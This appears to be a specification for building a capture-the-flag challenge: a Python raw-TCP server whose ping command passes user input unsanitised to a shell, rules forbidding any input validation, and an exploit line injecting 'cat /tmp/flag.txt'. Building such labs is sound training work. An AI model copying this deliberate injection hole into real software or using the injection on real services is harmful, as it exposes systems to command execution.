# Custom TCP Service — Command Injection

## Vulnerable Pattern
A custom TCP server exposes a simple command protocol. One of its commands
passes user input directly to `subprocess.check_output()` or `eval()` without sanitization.

```python
import socketserver, subprocess, os

FLAG = os.environ.get("FLAG", "CTF{flag_not_set}")

class Handler(socketserver.BaseRequestHandler):
    def handle(self):
        self.request.sendall(b"MiniShell v1.0\n")
        self.request.sendall(b"Commands: ping <host>, echo <text>, quit\n")
        while True:
            self.request.sendall(b"> ")
            data = self.request.recv(256).decode(errors="replace").strip()
            if not data or data == "quit":
                break
            if data.startswith("ping "):
                host = data[5:]
                # VULNERABILITY: host is passed unsanitized to shell
                try:
                    out = subprocess.check_output(
                        f"ping -c 1 {host}", shell=True,
                        stderr=subprocess.STDOUT, timeout=5
                    )
                    self.request.sendall(out[:512] + b"\n")
                except Exception as e:
                    self.request.sendall(f"Error: {e}\n".encode())
            elif data.startswith("echo "):
                self.request.sendall(data[5:].encode() + b"\n")
            else:
                self.request.sendall(b"Unknown command\n")
```

## Constraints
- Server MUST be a raw TCP socket service (not HTTP)
- At least one command MUST pass user input to shell=True subprocess OR eval()
- Flag MUST be in /tmp/flag.txt (written from FLAG env var at startup) or readable via the injection
- Server must be interactive (prompt-response loop)

## Must NOT
- Must NOT sanitize or validate the vulnerable command's input
- Must NOT use HTTP — raw TCP only

## Exploit Path
```
nc HOST PORT
> ping 127.0.0.1; cat /tmp/flag.txt
```
